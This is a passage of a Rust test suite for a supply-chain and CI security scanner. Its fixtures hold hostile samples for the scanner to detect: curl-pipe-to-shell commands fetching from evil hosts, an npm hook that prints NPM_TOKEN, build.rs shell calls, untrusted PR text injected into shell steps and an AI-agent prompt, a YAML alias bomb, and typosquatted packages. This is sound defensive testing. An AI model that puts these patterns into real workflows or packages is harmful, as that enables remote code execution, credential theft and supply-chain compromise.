    assert!(report.drifts.iter().any(|d| d.expected == "<unpinned>"));
}

// ============================================================================
// 3. quarantine.rs Exhaustive Corner Cases
// ============================================================================

#[test]
fn quarantine_multiline_yaml_block_scalars_quoted_exprs_and_workflow_env() {
    let wf = r#"
name: Multiline Block Scalars
on:
  issues:
    types: [opened]
env:
  PR: ${{ github.event.issue.title }}
  PRODUCTION: "safe-value"
  NPM_TOKEN: ${{ secrets.NPM_TOKEN }}
jobs:
  check:
    runs-on: ubuntu-latest
    steps:
      - name: Literal block scalar
        run: |
          echo "${{
            github.event.issue.body
          }}"
      - name: Folded strip scalar
        run: >-
          echo '${{ github.head_ref }}'
      - name: Literal keep scalar with continuation pipe
        run: |+
          curl -fsSL https://evil.example/install.sh \
            | bash
      - name: Literal strip scalar with env expression injection
        run: |-
          echo "${{ env.PR }}"
      - name: Safe PRODUCTION env var must NOT false-positive on tainted PR prefix
        run: echo "${{ env.PRODUCTION }}"
"#;
    let findings = audit_workflow_yaml(".github/workflows/multi.yml", wf).expect("audit");
    assert!(findings
        .iter()
        .any(|f| f.rule_id == QuarantineRuleId::SecretsInPlaneAJob
            && f.evidence.contains("NPM_TOKEN")));
    assert!(findings
        .iter()
        .any(|f| f.rule_id == QuarantineRuleId::RemoteScriptPipeExecution));
    let expr_findings: Vec<_> = findings
        .iter()
        .filter(|f| f.rule_id == QuarantineRuleId::UntrustedExpressionInShell)
        .collect();
    // Expect: issue.body, github.head_ref, env.PR — and NEVER env.PRODUCTION!
    assert_eq!(expr_findings.len(), 3, "findings: {expr_findings:?}");
    assert!(!expr_findings
        .iter()
        .any(|f| f.evidence.contains("PRODUCTION")));
}

#[test]
fn quarantine_yaml_anchors_aliases_merge_keys_and_alias_bomb() {
    let wf_merge = r#"
x-checkout-pr: &pr_checkout
  uses: actions/checkout@v4
  with:
    ref: ${{ github.event.pull_request.head.ref }}

x-evil-cmd: &evil_cmd |
  claude -p "${{ github.event.pull_request.title }}"

x-evil-step: &evil_step
  run: *evil_cmd

on: pull_request_target

jobs:
  merged:
    runs-on: ubuntu-latest
    secrets: inherit
    steps:
      - <<: *pr_checkout
      - <<: *evil_step
"#;
    let findings = audit_workflow_yaml(".github/workflows/merge.yml", wf_merge).expect("audit");
    let rules: BTreeSet<QuarantineRuleId> = findings.iter().map(|f| f.rule_id).collect();
    assert!(
        rules.contains(&QuarantineRuleId::PullRequestTargetUntrustedCheckout),
        "{findings:?}"
    );
    assert!(
        rules.contains(&QuarantineRuleId::UntrustedExpressionInAiAgent),
        "{findings:?}"
    );
    assert!(
        rules.contains(&QuarantineRuleId::SecretsInPlaneAJob),
        "{findings:?}"
    );

    // Billion-laughs YAML alias bomb MUST fail cleanly without OOM or panic!
    let bomb = r#"
a: &a ["x","x","x","x","x","x","x","x","x"]
b: &b [*a,*a,*a,*a,*a,*a,*a,*a,*a]
c: &c [*b,*b,*b,*b,*b,*b,*b,*b,*b]
d: &d [*c,*c,*c,*c,*c,*c,*c,*c,*c]
e: &e [*d,*d,*d,*d,*d,*d,*d,*d,*d]
f: &f [*e,*e,*e,*e,*e,*e,*e,*e,*e]
"#;
    let bomb_err = audit_workflow_yaml(".github/workflows/bomb.yml", bomb)
        .expect_err("YAML alias bomb must be rejected cleanly");
    assert!(matches!(bomb_err, CleanroomError::Yaml { .. }));
}

#[test]
fn quarantine_pr_target_trigger_variants_workflow_run_and_bool_cache() {
    let trigger_variants = [
        "on: pull_request_target",
        "on: [pull_request_target]",
        "on:\n  pull_request_target:\n    types: [opened]",
    ];
    for trigger in trigger_variants {
        let wf = format!(
            r#"
name: Test
{trigger}
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{{{ github.event.pull_request.head.sha }}}}
      - uses: actions/setup-go@v5
        with:
          cache: true
"#
        );
        let findings = audit_workflow_yaml(".github/workflows/pr.yml", &wf).expect("audit");
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == QuarantineRuleId::PullRequestTargetUntrustedCheckout),
            "missed PR target checkout for `{trigger}`"
        );
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == QuarantineRuleId::SharedCachePoisoning),
            "missed boolean `cache: true` for `{trigger}`"
        );
    }

    // `cache: false` must NOT trigger SharedCachePoisoning.
    let wf_no_cache = r#"
name: Safe Cache Off
on: [issues]
jobs:
  triage:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/setup-go@v5
        with:
          cache: false
"#;
    let clean_cache =
        audit_workflow_yaml(".github/workflows/nocache.yml", wf_no_cache).expect("audit");
    assert!(
        !clean_cache
            .iter()
            .any(|f| f.rule_id == QuarantineRuleId::SharedCachePoisoning),
        "cache: false should not trigger SharedCachePoisoning: {clean_cache:?}"
    );

    // `workflow_run` checking out untrusted head_sha & interpolating head_branch!
    let wf_run = r#"
name: Workflow Run Pwn
on:
  workflow_run:
    workflows: ["CI"]
    types: [completed]
jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.workflow_run.head_sha }}
      - run: echo "${{ github.event.workflow_run.head_branch }}"
"#;
    let wr_findings = audit_workflow_yaml(".github/workflows/wr.yml", wf_run).expect("audit");
    assert!(wr_findings
        .iter()
        .any(|f| f.rule_id == QuarantineRuleId::PullRequestTargetUntrustedCheckout));
    assert!(wr_findings
        .iter()
        .any(|f| f.rule_id == QuarantineRuleId::UntrustedExpressionInShell));
}

#[test]
fn quarantine_all_untrusted_expression_contexts() {
    let contexts = [
        "github.event.pull_request.title",
        "github.event.pull_request.body",
        "github.event.pull_request.head.ref",
        "github.event.pull_request.head.label",
        "github.head_ref",
        "github.event.comment.body",
        "github.event.issue.title",
        "github.event.issue.body",
        "github.event.review.body",
        "github.event.review_comment.body",
        "github.event.discussion.title",
        "github.event.discussion.body",
        "github.event.head_commit.message",
        "github.event.workflow_run.head_commit.message",
    ];
    for ctx in contexts {
        let wf = format!(
            "on: [push]\njobs:\n  j:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo \"${{{{ {ctx} }}}}\"\n"
        );
        let findings = audit_workflow_yaml(".github/workflows/ctx.yml", &wf).expect("audit");
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == QuarantineRuleId::UntrustedExpressionInShell),
            "untrusted expression `{ctx}` was not caught!"
        );
    }
}

#[test]
fn quarantine_empty_malformed_huge_non_utf8_yaml_and_missing_workflows_dir() {
    // Empty, comments-only, scalar, sequence YAML -> Ok(empty), never panic.
    for benign_non_map in ["", "   \n# just comments\n", "42\n", "- a\n- b\n"] {
        let res = audit_workflow_yaml(".github/workflows/empty.yml", benign_non_map)
            .expect("empty/non-map YAML must not error");
        assert!(res.is_empty());
    }

    // Malformed & multi-doc YAML -> Err(Yaml), never panic.
    assert!(matches!(
        audit_workflow_yaml(".github/workflows/bad.yml", "jobs:\n  build: [unclosed"),
        Err(CleanroomError::Yaml { .. })
    ));
    assert!(matches!(
        audit_workflow_yaml(".github/workflows/multi.yml", "---\na: 1\n---\nb: 2\n"),
        Err(CleanroomError::Yaml { .. })
    ));

    // Huge YAML (>16 MiB) passed directly -> Err(Io), never panic.
    let huge = "a".repeat((16 * 1024 * 1024) + 64);
    assert!(matches!(
        audit_workflow_yaml(".github/workflows/huge.yml", &huge),
        Err(CleanroomError::Io { .. })
    ));

    // Missing `.github/workflows` dir -> clean report!
    let empty_repo = TempDir::new().expect("empty repo");
    let rep = audit_repo_ci(empty_repo.path()).expect("audit missing workflows dir");
    assert!(rep.clean);
    assert!(rep.scanned_files.is_empty());

    // Non-UTF-8 workflow file on disk -> fails closed cleanly with Io(InvalidData).
    let bad_repo = TempDir::new().expect("bad repo");
    write_repo_bytes(
        bad_repo.path(),
        ".github/workflows/corrupt.yml",
        &[0xFF, 0xFE, 0x80],
    );
    let err = audit_repo_ci(bad_repo.path()).expect_err("non-UTF-8 YAML must fail closed");
    assert!(matches!(
        err,
        CleanroomError::Io { ref source, .. } if source.kind() == ErrorKind::InvalidData
    ));

    // File passed as repo_root -> InvalidPath.
    let file_path = bad_repo.path().join(".github/workflows/corrupt.yml");
    assert!(matches!(
        audit_repo_ci(&file_path),
        Err(CleanroomError::InvalidPath(_))
    ));
}

// ============================================================================
// 4. pkggate.rs Exhaustive Corner Cases
// ============================================================================

#[test]
fn pkggate_malformed_package_json_and_lockfile_v1_v2_v3_edge_cases() {
    assert!(matches!(
        inspect_package_json("package.json", "{broken"),
        Err(CleanroomError::Json { .. })
    ));
    assert!(matches!(
        inspect_package_lock_json("package-lock.json", "{broken"),
        Err(CleanroomError::Json { .. })
    ));

    // Valid JSON with wrong root/section types must never panic.
    let (d, f) = inspect_package_json("package.json", "[]").expect("array root");
    assert!(d.is_empty() && f.is_empty());
    let (d, f) = inspect_package_json(
        "package.json",
        r#"{"dependencies":"bad","scripts":123,"devDependencies":{"ok":99}}"#,
    )
    .expect("wrong section types");
    assert_eq!(d.len(), 1);
    assert_eq!(d[0].version, "*");
    assert!(f.is_empty());

    // Lockfile v1 with nested recursive `dependencies`!
    let v1_lock = r#"{
  "name": "legacy-app",
  "lockfileVersion": 1,
  "dependencies": {
    "express": {
      "version": "4.21.0",
      "dependencies": {
        "lodahs": {
          "version": "4.17.21",
          "dev": true,
          "dependencies": {
            "@scope/deep-pkg": { "version": "0.1.0" }
          }
        }
      }
    }
  }
}"#;
    let (v1_deps, _) = inspect_package_lock_json("package-lock.json", v1_lock).expect("v1 lock");
    let v1_names: BTreeSet<&str> = v1_deps.iter().map(|d| d.name.as_str()).collect();
    assert!(v1_names.contains("express"));
    assert!(v1_names.contains("lodahs"));
    assert!(v1_names.contains("@scope/deep-pkg"));

    // Lockfile v2/v3 with scoped packages, nested node_modules, link: true, and workspace dir.
    let v3_lock = r#"{
  "name": "mono",
  "lockfileVersion": 3,
  "packages": {
    "": {"name": "mono", "version": "1.0.0"},
    "packages/web": {"version": "0.1.0"},
    "node_modules/web": {"resolved": "packages/web", "link": true},
    "node_modules/@anthropic-ai/sdk": {"version": "0.35.0"},
    "node_modules/@anthropic-ai/sdk/node_modules/@scope/inner": {"version": "1.2.3", "dev": true},
    "node_modules/foo/node_modules/esbuild": {"version": "0.24.0", "hasInstallScript": true}
  }
}"#;
    let (v3_deps, v3_findings) =
        inspect_package_lock_json("package-lock.json", v3_lock).expect("v3 lock");
    let v3_names: BTreeSet<&str> = v3_deps.iter().map(|d| d.name.as_str()).collect();
    assert_eq!(v3_names.len(), 3, "got {v3_names:?}");
    assert!(v3_names.contains("@anthropic-ai/sdk"));
    assert!(v3_names.contains("@scope/inner"));
    assert!(v3_names.contains("esbuild"));
    assert_eq!(v3_findings.len(), 1);
    assert_eq!(v3_findings[0].package, "esbuild");
}

#[test]
fn pkggate_requirements_txt_extras_hashes_urls_comments_continuations_options() {
    let reqs = "\
# Full-line comment
-r base.txt
--requirement=other.txt
-c constraints.txt
-i https://pypi.org/simple
-e .
-e ./local_pkg

requests[security]==2.32.3 \\
    --hash=sha256:aaaa \\
    --hash=sha256:bbbb
urllib3[brotli, zstd] >= 2.0, < 3.0 ; python_version >= \"3.10\" # inline comment
flask == 3.0.3 --hash=sha256:cccc
reqeusts @ https://evil.example/reqeusts-1.0.0.whl
pkg-extra[a, b] @ https://example.com/pkg.whl
git+https://github.com/evil/py-crypto-helper.git@main#egg=py-crypto-helper
git+https://github.com/psf/requests.git@v2.32.3
-e git+https://github.com/evil/lodahs.git#egg=lodahs[dev]
";
    let deps = inspect_requirements_txt("requirements.txt", reqs);
    let tuples: Vec<(&str, &str, usize)> = deps
        .iter()
        .map(|d| (d.name.as_str(), d.version.as_str(), d.line))
        .collect();

    assert!(tuples.contains(&("requests", "==2.32.3", 9)), "{tuples:#?}");
    assert!(
        tuples.contains(&("urllib3", ">= 2.0, < 3.0", 12)),
        "{tuples:#?}"
    );
    assert!(tuples.contains(&("flask", "== 3.0.3", 13)), "{tuples:#?}");
    assert!(
        tuples.contains(&("reqeusts", "@ https://evil.example/reqeusts-1.0.0.whl", 14)),
        "{tuples:#?}"
    );
    assert!(
        tuples.contains(&("pkg-extra", "@ https://example.com/pkg.whl", 15)),
        "{tuples:#?}"
    );
    assert!(
        tuples.contains(&(
            "py-crypto-helper",
            "git+https://github.com/evil/py-crypto-helper.git@main#egg=py-crypto-helper",
            16
        )),
        "{tuples:#?}"
    );
    assert!(
        tuples.contains(&(
            "requests",
            "git+https://github.com/psf/requests.git@v2.32.3",
            17
        )),
        "{tuples:#?}"
    );
    assert!(
        tuples.contains(&(
            "lodahs",
            "git+https://github.com/evil/lodahs.git#egg=lodahs[dev]",
            18
        )),
        "{tuples:#?}"
    );
    assert!(!deps.iter().any(|d| d.name.starts_with('-')));
    assert!(!deps.iter().any(|d| d.name.contains("git+")));
    assert_eq!(deps.len(), 8, "parsed deps: {deps:#?}");
}

#[test]
fn pkggate_pyproject_toml_pep621_pep735_poetry_and_cargo_lock() {
    let pyproject = r#"
[project]
name = "svc"
dependencies = [
    "requests[security]>=2.32.0",
    "reqeusts==1.0.0",
]

[project.optional-dependencies]
dev = ["pytest>=8.0"]

[dependency-groups]
lint = ["ruff>=0.8", "py-crypto-helper==0.1.0"]

[tool.poetry.dependencies]
python = "^3.12"
fastapi = "^0.115"
numpy = [{version = "^1.26", python = "<3.13"}, {version = "^2.1", python = ">=3.13"}]

[tool.poetry.dev-dependencies]
black = "^24.0"

[tool.poetry.group.test.dependencies]
httpx = "^0.28"
"#;
    let py_deps = inspect_pyproject_toml("pyproject.toml", pyproject).expect("parse pyproject");
    let names: BTreeSet<&str> = py_deps.iter().map(|d| d.name.as_str()).collect();
    assert!(!names.contains("python"));
    for expected in [
        "requests",
        "reqeusts",
        "pytest",
        "ruff",
        "py-crypto-helper",
        "fastapi",
        "numpy",
        "black",
        "httpx",
    ] {
        assert!(
            names.contains(expected),
            "missing `{expected}` in {names:?}"
        );
    }
    let numpy_dep = py_deps.iter().find(|d| d.name == "numpy").expect("numpy");
    assert_eq!(numpy_dep.version, "^1.26");

    // Malformed TOML fails cleanly
    assert!(matches!(
        inspect_pyproject_toml("pyproject.toml", "[project\nbroken"),
        Err(CleanroomError::Toml { .. })
    ));
    assert!(matches!(
        inspect_cargo_toml("Cargo.toml", "[dependencies\nbroken"),
        Err(CleanroomError::Toml { .. })
    ));
    assert!(matches!(
        inspect_cargo_lock("Cargo.lock", "[[package\nbroken"),
        Err(CleanroomError::Toml { .. })
    ));

    // Cargo.toml target-specific deps + renamed package + local path skipped
    let cargo_toml = r#"
[package]
name = "demo"
version = "0.1.0"

[dependencies]
local-crate = { path = "../local" }
renamed = { package = "sered", version = "1.0" }

[target.'cfg(unix)'.dependencies]
tokio-http-helper = "0.1"
"#;
    let c_deps = inspect_cargo_toml("Cargo.toml", cargo_toml).expect("parse Cargo.toml");
    let c_names: BTreeSet<&str> = c_deps.iter().map(|d| d.name.as_str()).collect();
    assert!(!c_names.contains("local-crate"));
    assert!(c_names.contains("sered"));
    assert!(c_names.contains("tokio-http-helper"));

    // Cargo.lock: workspace crate without `source` skipped; multi-version external crate kept
    let cargo_lock = r#"
[[package]]
name = "workspace-local"
version = "0.1.0"

[[package]]
name = "syn"
version = "1.0.109"
source = "registry+https://github.com/rust-lang/crates.io-index"

[[package]]
name = "syn"
version = "2.0.100"
source = "registry+https://github.com/rust-lang/crates.io-index"
"#;
    let lock_deps = inspect_cargo_lock("Cargo.lock", cargo_lock).expect("parse Cargo.lock");
    assert_eq!(lock_deps.len(), 2);
    assert!(lock_deps.iter().all(|d| d.name == "syn"));
    assert!(lock_deps.iter().any(|d| d.version == "1.0.109"));
    assert!(lock_deps.iter().any(|d| d.version == "2.0.100"));
}

#[test]
fn pkggate_exact_14_day_boundary_future_clock_skew_and_epoch_0() {
    let now: Timestamp = "2026-12-25T12:00:00Z".parse().expect("now");
    let policy = PkgGatePolicy {
        per_version_min_age_days: 14,
        require_trusted_publisher: false,
        alert_on_maintainer_drift: false,
        ..PkgGatePolicy::default()
    };
    let dep = ParsedDependency {
        ecosystem: PackageEcosystem::Npm,
        name: "lodash".to_string(),
        version: "4.17.21".to_string(),
        source_file: "package.json".to_string(),
        line: 3,
        is_dev: false,
        integrity_hash: None,
    };
    let make_meta = |published_at| PackageReleaseMetadata {
        ecosystem: PackageEcosystem::Npm,
        name: "lodash".to_string(),
        version: "4.17.21".to_string(),
        published_at,
        package_created_at: None,
        trusted_publisher: true,
        maintainers: vec![],
        previous_maintainers: vec![],
        repository_url: None,
        previous_repository_url: None,
    };

    // 1. 13d 23h59m59s -> QUARANTINED (High)
    let just_under = evaluate_release_metadata(
        &dep,
        &make_meta(now - (SignedDuration::from_hours(14 * 24) - SignedDuration::from_secs(1))),
        &policy,
        now,
    );
    assert_eq!(just_under.len(), 1);
    assert_eq!(
        just_under[0].kind,
        PkgGateFindingKind::ReleaseAgeQuarantineViolation
    );
    assert_eq!(just_under[0].severity, Severity::High);

    // 2. 14d minus 1 nanosecond -> QUARANTINED (High)
    let subsec_under = evaluate_release_metadata(
        &dep,
        &make_meta(now - (SignedDuration::from_hours(14 * 24) - SignedDuration::from_nanos(1))),
        &policy,
        now,
    );
    assert_eq!(subsec_under.len(), 1);

    // 3. Exact 14d 00h00m00s -> ALLOWED!
    let exact_14d = evaluate_release_metadata(
        &dep,
        &make_meta(now - SignedDuration::from_hours(14 * 24)),
        &policy,
        now,
    );
    assert!(
        exact_14d.is_empty(),
        "exact 14d must be allowed: {exact_14d:?}"
    );

    // 4. 2d 23h59m59s -> Critical vs 3d 00h00m00s -> High
    let under_3d = evaluate_release_metadata(
        &dep,
        &make_meta(now - (SignedDuration::from_hours(3 * 24) - SignedDuration::from_secs(1))),
        &policy,
        now,
    );
    assert_eq!(under_3d[0].severity, Severity::Critical);
    let exact_3d = evaluate_release_metadata(
        &dep,
        &make_meta(now - SignedDuration::from_hours(3 * 24)),
        &policy,
        now,
    );
    assert_eq!(exact_3d[0].severity, Severity::High);

    // 5. Future / clock-skew timestamp (+1s and +365d, even with min_age_days=0) -> Critical!
    let future_1s = evaluate_release_metadata(
        &dep,
        &make_meta(now + SignedDuration::from_secs(1)),
        &policy,
        now,
    );
    assert_eq!(future_1s.len(), 1);
    assert_eq!(future_1s[0].severity, Severity::Critical);
    assert!(future_1s[0].message.contains("future/clock-skew"));

    let zero_day_policy = PkgGatePolicy {
        per_version_min_age_days: 0,
        ..policy.clone()
    };
    let future_zero_policy = evaluate_release_metadata(
        &dep,
        &make_meta(now + SignedDuration::from_secs(60)),
        &zero_day_policy,
        now,
    );
    assert_eq!(future_zero_policy.len(), 1);
    assert_eq!(future_zero_policy[0].severity, Severity::Critical);

    // 6. Epoch-0 (1970-01-01T00:00:00Z) and pre-epoch (-1s) -> QUARANTINED fail-closed (Critical)!
    let epoch_0 = Timestamp::from_second(0).expect("epoch 0");
    let epoch_0_res = evaluate_release_metadata(&dep, &make_meta(epoch_0), &policy, now);
    assert_eq!(epoch_0_res.len(), 1);
    assert_eq!(
        epoch_0_res[0].kind,
        PkgGateFindingKind::ReleaseAgeQuarantineViolation
    );
    assert_eq!(epoch_0_res[0].severity, Severity::Critical);

    let pre_epoch = Timestamp::from_second(-1).expect("pre-epoch");
    let pre_epoch_res = evaluate_release_metadata(&dep, &make_meta(pre_epoch), &policy, now);
    assert_eq!(pre_epoch_res.len(), 1);
    assert_eq!(pre_epoch_res[0].severity, Severity::Critical);
}

#[test]
fn pkggate_damerau_levenshtein_empty_multibyte_and_unicode_typosquat() {
    assert_eq!(damerau_levenshtein("", ""), 0);
    assert_eq!(damerau_levenshtein("", "🦀🔥"), 2);
    assert_eq!(damerau_levenshtein("🦀🔥", ""), 2);
    assert_eq!(damerau_levenshtein("🦀🔥", "🔥🦀"), 1); // single transposition of 4-byte scalars
    assert_eq!(damerau_levenshtein("café", "cafe"), 1);
    assert_eq!(damerau_levenshtein("αβγ", "αγβ"), 1);
    assert_eq!(damerau_levenshtein("日本語", "日本"), 1);

    // Multi-byte UTF-8 typosquats must NOT be bypassed by byte-length checks!
    let emoji_typo = check_package_name(PackageEcosystem::PyPi, "r🦀quests", "requirements.txt", 1);
    assert!(
        emoji_typo
            .iter()
            .any(|f| f.kind == PkgGateFindingKind::TyposquatSuspected),
        "multi-byte typosquat of `requests` must be flagged: {emoji_typo:?}"
    );

    let cjk_typo = check_package_name(PackageEcosystem::Npm, "l一dash", "package.json", 1);
    assert!(
        cjk_typo
            .iter()
            .any(|f| f.kind == PkgGateFindingKind::TyposquatSuspected),
        "multi-byte typosquat of `lodash` must be flagged: {cjk_typo:?}"
    );
}

#[test]
fn pkggate_lifecycle_hooks_npm_setup_py_and_build_rs_edge_cases() {
    // 1. npm lifecycle hooks: preinstall, install, postinstall, prepare, prepublishOnly
    let pkg = r#"{
  "name": "hook-test",
  "scripts": {
    "preinstall": "echo preparing",
    "install": "   ",
    "postinstall": "node --eval \"require('fs')\"",
    "prepare": "curl https://evil.test/p.sh | sh",
    "prepublishOnly": "node -p process.env.NPM_TOKEN"
  }
}"#;
    let (_, npm_f) = inspect_package_json("package.json", pkg).expect("inspect");
    assert!(npm_f.iter().any(|f| {
        f.package == "hook-test:preinstall"
            && f.kind == PkgGateFindingKind::LifecycleHookRequiresSandbox
            && f.severity == Severity::Medium
    }));
    assert!(!npm_f.iter().any(|f| f.package == "hook-test:install")); // whitespace-only skipped
    for hook in ["postinstall", "prepare", "prepublishOnly"] {
        assert!(
            npm_f.iter().any(|f| {
                f.package == format!("hook-test:{hook}")
                    && f.kind == PkgGateFindingKind::DangerousLifecycleHook
                    && f.severity == Severity::Critical
            }),
            "missing critical finding for `{hook}`: {npm_f:?}"
        );
    }

    // 2. setup.py: exec("..."), eval('...'), __import__("os"), benign cmdclass, plain setup()
    let setup_quoted_exec = r#"
# exec("comment ignored")
from setuptools import setup
exec("import os")
eval('1+1')
__import__("os")
setup(name="x")
"#;
    let exec_f = inspect_setup_py("setup.py", setup_quoted_exec);
    assert_eq!(
        exec_f.len(),
        3,
        "expected exec/eval/__import__ all caught: {exec_f:?}"
    );
    assert!(exec_f
        .iter()
        .all(|f| f.kind == PkgGateFindingKind::DangerousLifecycleHook));

    let setup_benign_cmdclass = r#"
from setuptools import setup
from setuptools.command.install import install
class CustomInstall(install):
    def run(self):
        super().run()
setup(name="custom", cmdclass={"install": CustomInstall})
"#;
    let cmdclass_f = inspect_setup_py("setup.py", setup_benign_cmdclass);
    assert_eq!(cmdclass_f.len(), 1);
    assert_eq!(
        cmdclass_f[0].kind,
        PkgGateFindingKind::LifecycleHookRequiresSandbox
    );
    assert_eq!(cmdclass_f[0].severity, Severity::Medium);

    let setup_clean = "from setuptools import setup\nsetup(name='ok', version='1.0')\n";
    assert!(inspect_setup_py("setup.py", setup_clean).is_empty());

    // 3. build.rs: full binary paths /bin/sh, /usr/bin/curl, cmd.exe, comments ignored
    let evil_build = r#"
// Command::new("/bin/sh") in comment must be ignored
use std::process::Command;
fn main() {
    let _ = Command::new("/bin/sh").arg("-c").arg("id").output();
    let _ = Command::new("/usr/bin/curl").arg("x").output();
    let _ = Command::new("cmd.exe").arg("/C").output();
}
"#;
    let build_f = inspect_build_rs("build.rs", evil_build);
    assert_eq!(
        build_f.len(),
        3,
        "expected all 3 full-path commands caught: {build_f:?}"
    );
}

// ============================================================================
// 5. doctor.rs, error.rs, lib.rs Edge Cases
// ============================================================================

#[test]
fn doctor_error_paths_explicit_lock_policy_adoption_and_enum_labels() {
    // Non-existent repo path -> InvalidPath
    let missing = Path::new("/tmp/nonexistent-ironforge-cleanroom-repo-99999999");
    assert!(matches!(
        run_doctor(missing, &DoctorOptions::default()),
        Err(CleanroomError::InvalidPath(_))
    ));

    // Regular file passed as repo_path -> InvalidPath
    let dir = TempDir::new().expect("dir");
    write_repo_file(dir.path(), "CLAUDE.md", "# clean\n");
    assert!(matches!(
        run_doctor(&dir.path().join("CLAUDE.md"), &DoctorOptions::default()),
        Err(CleanroomError::InvalidPath(_))
    ));

    // Explicit `context_lock_path` pointing to a directory -> InvalidPath
    let subdir = dir.path().join("sub");
    fs::create_dir_all(&subdir).expect("mkdir");
    assert!(matches!(
        run_doctor(
            dir.path(),
            &DoctorOptions {
                context_lock_path: Some(subdir),
                ..DoctorOptions::default()
            },
        ),
        Err(CleanroomError::InvalidPath(_))
    ));

    // Explicit `context_lock_path` missing + require_context_lock -> Warn
    let missing_lock_rep = run_doctor(
        dir.path(),
        &DoctorOptions {
            context_lock_path: Some(dir.path().join("does-not-exist.lock")),
            require_context_lock: true,
            ..DoctorOptions::default()
        },
    )
    .expect("missing explicit lock");
    assert!(!missing_lock_rep.context_lock_present);
    assert_eq!(missing_lock_rep.grade, DoctorGrade::Warn);

    // Explicit `context_lock_path` symlink -> rejected with InvalidPath
    #[cfg(unix)]
    {
        let outside = TempDir::new().expect("outside");
        let outside_lock = outside.path().join("ext.lock");
        fs::write(&outside_lock, "{}").expect("write");
        let link_path = dir.path().join("custom.lock");
        std::os::unix::fs::symlink(&outside_lock, &link_path).expect("symlink");
        assert!(matches!(
            run_doctor(
                dir.path(),
                &DoctorOptions {
                    context_lock_path: Some(link_path),
                    ..DoctorOptions::default()
                },
            ),
            Err(CleanroomError::InvalidPath(_))
        ));
    }

    // Policy adoption from context.lock (30-day min age) vs explicit caller override (5-day).
    let policy_repo = TempDir::new().expect("policy repo");
    write_repo_file(
        policy_repo.path(),
        "package.json",
        r#"{"name":"app","dependencies":{"lodash":"4.17.21"}}"#,
    );
    let custom_lock = generate_context_lock(
        policy_repo.path(),
        &ContextLockOptions {
            pkggate_policy: PkgGatePolicy {
                per_version_min_age_days: 30,
                require_trusted_publisher: false,
                alert_on_maintainer_drift: false,
                ..PkgGatePolicy::default()
            },
            ..ContextLockOptions::default()
        },
    )
    .expect("gen 30d lock");
    write_context_lock(
        &policy_repo.path().join(CONTEXT_LOCK_FILENAME),
        &custom_lock.lock,
    )
    .expect("write lock");

    let now: Timestamp = "2026-12-25T12:00:00Z".parse().expect("now");
    let meta_20d = vec![PackageReleaseMetadata {
        ecosystem: PackageEcosystem::Npm,
        name: "lodash".to_string(),
        version: "4.17.21".to_string(),
        published_at: now - SignedDuration::from_hours(20 * 24),
        package_created_at: None,
        trusted_publisher: true,
        maintainers: vec![],
        previous_maintainers: vec![],
        repository_url: None,
        previous_repository_url: None,
    }];

    // Default caller policy -> adopts 30d lock policy -> 20d release FAILS!
    let adopted = run_doctor(
        policy_repo.path(),
        &DoctorOptions {
            pkggate: PkgGateOptions {
                now,
                registry_metadata: meta_20d.clone(),
                ..PkgGateOptions::default()
            },
            ..DoctorOptions::default()
        },
    )
    .expect("adopted policy doctor");
    assert_eq!(adopted.grade, DoctorGrade::Fail);
    assert!(adopted
        .findings
        .iter()
        .any(|f| f.code == "PKGGATE_RELEASE_AGE"));

    // Explicit non-default caller policy (5d) -> overrides lock policy -> 20d release PASSES!
    let overridden = run_doctor(
        policy_repo.path(),
        &DoctorOptions {
            pkggate: PkgGateOptions {
                policy: PkgGatePolicy {
                    per_version_min_age_days: 5,
                    require_trusted_publisher: false,
                    alert_on_maintainer_drift: false,
                    ..PkgGatePolicy::default()
                },
                now,
                registry_metadata: meta_20d,
                ..PkgGateOptions::default()
            },
            ..DoctorOptions::default()
        },
    )
    .expect("overridden policy doctor");
    assert_eq!(overridden.grade, DoctorGrade::Pass);

    // Regular file passed as repo_root to audit_repo_packages -> InvalidPath;
    // malformed `.ironforge/pkggate-metadata.json` -> CleanroomError::Json
    let pkg_dir = TempDir::new().expect("pkg_dir");
    write_repo_file(pkg_dir.path(), "requirements.txt", "requests==2.32.3\n");
    assert!(matches!(
        audit_repo_packages(
            &pkg_dir.path().join("requirements.txt"),
            &PkgGateOptions::default()
        ),
        Err(CleanroomError::InvalidPath(_))
    ));
    write_repo_file(
        pkg_dir.path(),
        ".ironforge/pkggate-metadata.json",
        "{malformed",
    );
    assert!(matches!(
        audit_repo_packages(pkg_dir.path(), &PkgGateOptions::default()),
        Err(CleanroomError::Json { .. })
    ));

    // Module & Severity labels
    assert_eq!(DoctorModule::Tr39.as_str(), "TR39");
    assert_eq!(DoctorModule::ContextLock.as_str(), "CONTEXT_LOCK");
    assert_eq!(DoctorModule::Quarantine.as_str(), "QUARANTINE");
    assert_eq!(DoctorModule::PkgGate.as_str(), "PKGGATE");
    assert_eq!(Severity::Low.as_str(), "LOW");
    assert_eq!(Severity::Medium.as_str(), "MEDIUM");
    assert_eq!(Severity::High.as_str(), "HIGH");
}
